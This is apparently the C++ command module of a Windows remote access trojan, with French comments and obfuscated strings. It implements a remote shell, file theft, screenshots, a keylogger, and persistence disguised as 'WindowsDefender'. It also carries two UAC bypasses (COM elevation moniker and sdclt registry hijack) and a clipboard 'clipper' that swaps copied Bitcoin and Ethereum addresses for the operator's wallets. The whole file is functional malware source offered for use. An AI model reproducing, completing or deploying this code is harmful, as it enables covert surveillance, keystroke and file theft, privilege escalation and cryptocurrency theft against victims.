#include "commands.hpp"
#include "../stealer/screenshot.hpp"
#include "../util/persist.hpp"
#include "../util/xstr.hpp"
#include <windows.h>
#include <tlhelp32.h>
#include <filesystem>
#include <fstream>
#include <sstream>
#include <iomanip>
#include <thread>
#include <atomic>
#include <mutex>
#include <curl/curl.h>

namespace fs = std::filesystem;
namespace rat {

static std::atomic<bool> kl_run{false};
static std::mutex        kl_mtx;
static std::string       kl_buf;

static void kl_thread() {
    RAWINPUTDEVICE rid;
    rid.usUsagePage = 0x01;
    rid.usUsage     = 0x06;
    rid.dwFlags     = RIDEV_INPUTSINK;
    rid.hwndTarget  = GetForegroundWindow();
    RegisterRawInputDevices(&rid, 1, sizeof(rid));

    MSG msg;
    while (kl_run && GetMessage(&msg, nullptr, 0, 0)) {
        if (msg.message == WM_INPUT) {
            UINT sz = 0;
            GetRawInputData(reinterpret_cast<HRAWINPUT>(msg.lParam),
                            RID_INPUT, nullptr, &sz, sizeof(RAWINPUTHEADER));
            std::vector<BYTE> buf(sz);
            if (GetRawInputData(reinterpret_cast<HRAWINPUT>(msg.lParam),
                                RID_INPUT, buf.data(), &sz,
                                sizeof(RAWINPUTHEADER)) == sz) {
                auto* raw = reinterpret_cast<RAWINPUT*>(buf.data());
                if (raw->header.dwType == RIM_TYPEKEYBOARD) {
                    auto& kb = raw->data.keyboard;
                    if (kb.Flags == RI_KEY_MAKE) {
                        BYTE state[256] = {};
                        GetKeyboardState(state);
                        char ch[4] = {};
                        int r = ToAscii(kb.VKey, kb.MakeCode, state,
                                        reinterpret_cast<WORD*>(ch), 0);
                        if (r > 0) {
                            std::lock_guard<std::mutex> lg(kl_mtx);
                            kl_buf.append(ch, r);
                        }
                    }
                }
            }
        }
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    RAWINPUTDEVICE rid2{0x01, 0x06, RIDEV_REMOVE, nullptr};
    RegisterRawInputDevices(&rid2, 1, sizeof(rid2));
}

static CommandResult shell(const std::string& args) {
    std::string cmd = XS("cmd.exe /c ") + args + XS(" 2>&1");
    FILE* p = _popen(cmd.c_str(), "r");
    if (!p) return {false, XS("popen failed")};
    std::string out; char buf[4096];
    while (fgets(buf, sizeof(buf), p)) out += buf;
    _pclose(p);
    return {true, out.empty() ? XS("(no output)") : out};
}

CommandResult dispatch(const std::string& cmd) {
    if (cmd.empty() || cmd[0] != '!') return {false, XS("Not a command")};
    std::istringstream ss(cmd.substr(1));
    std::string verb; ss >> verb;
    std::string rest; std::getline(ss, rest);
    if (!rest.empty() && rest[0] == ' ') rest = rest.substr(1);

    if (verb == XS("shell"))    return shell(rest);

    if (verb == XS("download")) {
        if (!fs::exists(rest)) return {false, XS("Not found: ") + rest};
        return {true, "", rest};
    }

    if (verb == XS("screenshot")) {
        std::string p = stealer::take_screenshot();
        return {!p.empty(), p.empty() ? XS("Failed") : "ok", p};
    }

    if (verb == XS("ls")) {
        std::string target = rest.empty() ? "." : rest;
        std::ostringstream o; std::error_code ec;
        for (auto& e : fs::directory_iterator(target, ec))
            o << (e.is_directory() ? XS("[D] ") : XS("[F] "))
              << e.path().filename().string() << "\n";
        return {!ec, o.str().empty() ? XS("(empty)") : o.str()};
    }

    if (verb == XS("cd")) {
        std::error_code ec; fs::current_path(rest, ec);
        return {!ec, ec ? ec.message() : XS("CWD: ") + fs::current_path().string()};
    }

    if (verb == XS("rm")) {
        std::error_code ec; fs::remove_all(rest, ec);
        return {!ec, ec ? ec.message() : XS("Deleted: ") + rest};
    }

    if (verb == XS("ps")) {
        HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snap == INVALID_HANDLE_VALUE) return {false, XS("Snapshot failed")};
        std::ostringstream o; PROCESSENTRY32 pe; pe.dwSize = sizeof(pe);
        if (Process32First(snap, &pe)) do {
            o << std::setw(6) << pe.th32ProcessID << " " << pe.szExeFile << "\n";
        } while (Process32Next(snap, &pe));
        CloseHandle(snap);
        return {true, o.str()};
    }

    if (verb == XS("kill")) {
        DWORD pid = std::stoul(rest);
        HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
        if (!h) return {false, XS("Cannot open ") + rest};
        bool ok = TerminateProcess(h, 1) != 0;
        CloseHandle(h);
        return {ok, ok ? XS("Killed ") + rest : XS("Failed")};
    }

    if (verb == XS("keylog")) {
        if (rest == XS("start")) {
            if (kl_run) return {false, XS("Already running")};
            kl_run = true;
            { std::lock_guard<std::mutex> lg(kl_mtx); kl_buf.clear(); }
            std::thread(kl_thread).detach();
            return {true, XS("Keylogger started")};
        }
        if (rest == XS("stop")) {
            if (!kl_run) return {false, XS("Not running")};
            kl_run = false;
            return {true, XS("Keylogger stopped")};
        }
        if (rest == XS("dump")) {
            std::lock_guard<std::mutex> lg(kl_mtx);
            std::string out = kl_buf; kl_buf.clear();
            return {true, out.empty() ? XS("(nothing)") : out};
        }
        return {false, XS("Usage: !keylog start|stop|dump")};
    }

    if (verb == XS("persist")) {
        char self[MAX_PATH]; GetModuleFileNameA(nullptr, self, MAX_PATH);
        bool ok = persist::add_registry_run(XS("WindowsDefender"), self);
        ok |= persist::add_scheduled_task(XS("WindowsDefender"), self);
        return {ok, ok ? XS("Persistence installed") : XS("Failed")};
    }

    if (verb == XS("elevate")) {
        char self[MAX_PATH]; GetModuleFileNameA(nullptr, self, MAX_PATH);
        // COM elevation moniker — plus furtif que fodhelper
        BIND_OPTS3 bo{}; bo.cbStruct = sizeof(bo);
        bo.hwnd = nullptr; bo.dwClassContext = CLSCTX_LOCAL_SERVER;
        IShellDispatch2* pShell = nullptr;
        std::wstring moniker = L"Elevation:Administrator!new:{A3520371-DA7E-4E44-B05C-B2F87EF4C17E}";
        HRESULT hr = CoGetObject(moniker.c_str(), &bo, IID_IShellDispatch2,
                                 reinterpret_cast<void**>(&pShell));
        if (SUCCEEDED(hr) && pShell) {
            std::wstring ws(self, self + strlen(self));
            VARIANT vEmpty{}; vEmpty.vt = VT_EMPTY;
            VARIANT vFile; vFile.vt = VT_BSTR;
            vFile.bstrVal = SysAllocString(ws.c_str());
            pShell->ShellExecuteW(vFile.bstrVal,vEmpty,vEmpty,vEmpty,vEmpty);
            SysFreeString(vFile.bstrVal);
            pShell->Release();
            return {true, XS("UAC bypass attempted (COM)")};
        }
        // Fallback sdclt
        HKEY hk;
        std::string rp = XS("Software\\Classes\\exefile\\shell\\runas\\command");
        RegCreateKeyExA(HKEY_CURRENT_USER, rp.c_str(), 0, nullptr,
                        REG_OPTION_NON_VOLATILE, KEY_WRITE, nullptr, &hk, nullptr);
        RegSetValueExA(hk, nullptr, 0, REG_SZ,
                       reinterpret_cast<const BYTE*>(self), strlen(self)+1);
        RegCloseKey(hk);
        ShellExecuteA(nullptr, XS("open").c_str(),
                      XS("C:\\Windows\\System32\\sdclt.exe").c_str(),
                      nullptr, nullptr, SW_HIDE);
        Sleep(2000);
        RegDeleteKeyA(HKEY_CURRENT_USER, rp.c_str());
        return {true, XS("UAC bypass attempted (sdclt)")};
    }

    if (verb == XS("clip")) {
        std::istringstream clip_ss(rest);
        std::string sub; clip_ss >> sub;
        std::string text; std::getline(clip_ss, text);
        if (!text.empty() && text[0] == ' ') text = text.substr(1);
        if (sub == XS("get")) {
            if (!OpenClipboard(nullptr)) return {false, XS("Failed")};
            HANDLE h = GetClipboardData(CF_TEXT);
            if (!h) { CloseClipboard(); return {false, XS("Empty")}; }
            std::string out(static_cast<char*>(GlobalLock(h)));
            GlobalUnlock(h); CloseClipboard();
            return {true, out};
        }
        if (sub == XS("set")) {
            HGLOBAL m = GlobalAlloc(GMEM_MOVEABLE, text.size()+1);
            memcpy(GlobalLock(m), text.c_str(), text.size()+1);
            GlobalUnlock(m);
            OpenClipboard(nullptr); EmptyClipboard();
            SetClipboardData(CF_TEXT, m); CloseClipboard();
            return {true, XS("Set")};
        }
        return {false, XS("Usage: !clip get|set <text>")};
    }

    if (verb == XS("msgbox")) {
        std::string msg = rest;
        std::thread t([msg]() {
            MessageBoxA(nullptr, msg.c_str(),
                        XS("System").c_str(),
                        MB_OK | MB_ICONINFORMATION);
        });
        t.detach();
        return {true, XS("Shown")};
    }

    if (verb == XS("open")) {
        ShellExecuteA(nullptr, XS("open").c_str(), rest.c_str(),
                      nullptr, nullptr, SW_SHOWNORMAL);
        return {true, XS("Opened: ") + rest};
    }

    if (verb == XS("clipper")) {
        // Clipper crypto — surveille et remplace les adresses wallet
        static std::atomic<bool> clipper_run{false};
        if (rest == XS("start")) {
            if (clipper_run) return {false, XS("Already running")};
            clipper_run = true;
            std::thread([]() {
                // Adresse BTC/ETH à substituer — FILL: mettre ta propre adresse
                const std::string btc_addr = XS("FILL_BTC_ADDRESS");
                const std::string eth_addr = XS("FILL_ETH_ADDRESS");
                std::string last;
                while (clipper_run) {
                    Sleep(500);
                    if (!OpenClipboard(nullptr)) continue;
                    HANDLE h = GetClipboardData(CF_TEXT);
                    if (!h) { CloseClipboard(); continue; }
                    std::string clip(static_cast<char*>(GlobalLock(h)));
                    GlobalUnlock(h); CloseClipboard();
                    if (clip == last) continue;
                    last = clip;
                    std::string replace;
                    // BTC: 26-35 chars, commence par 1/3/bc1
                    if ((clip.size()>=26 && clip.size()<=35 &&
                         (clip[0]=='1'||clip[0]=='3')) ||
                        (clip.size()>=42 && clip.substr(0,3)=="bc1"))
                        replace = btc_addr;
                    // ETH: 42 chars, commence par 0x
                    else if (clip.size()==42 && clip.substr(0,2)=="0x")
                        replace = eth_addr;
                    if (!replace.empty()) {
                        HGLOBAL m = GlobalAlloc(GMEM_MOVEABLE, replace.size()+1);
                        memcpy(GlobalLock(m), replace.c_str(), replace.size()+1);
                        GlobalUnlock(m);
                        OpenClipboard(nullptr); EmptyClipboard();
                        SetClipboardData(CF_TEXT, m); CloseClipboard();
                        last = replace;
                    }
                }
            }).detach();
            return {true, XS("Clipper started")};
        }
        if (rest == XS("stop")) {
            clipper_run = false;
            return {true, XS("Clipper stopped")};
        }
        return {false, XS("Usage: !clipper start|stop")};
    }

    if (verb == XS("exit")) ExitProcess(0);

    if (verb == XS("help")) return {true,
        XS("!shell <cmd>\n!download <path>\n!screenshot\n")
        XS("!ls [path]\n!cd <path>\n!rm <path>\n")
        XS("!ps\n!kill <pid>\n!keylog start|stop|dump\n")
        XS("!persist\n!elevate\n!msgbox <text>\n")
        XS("!open <path>\n!clip get|set <text>\n")
        XS("!clipper start|stop\n!exit")};

    return {false, XS("Unknown. Send !help")};
}

} // namespace rat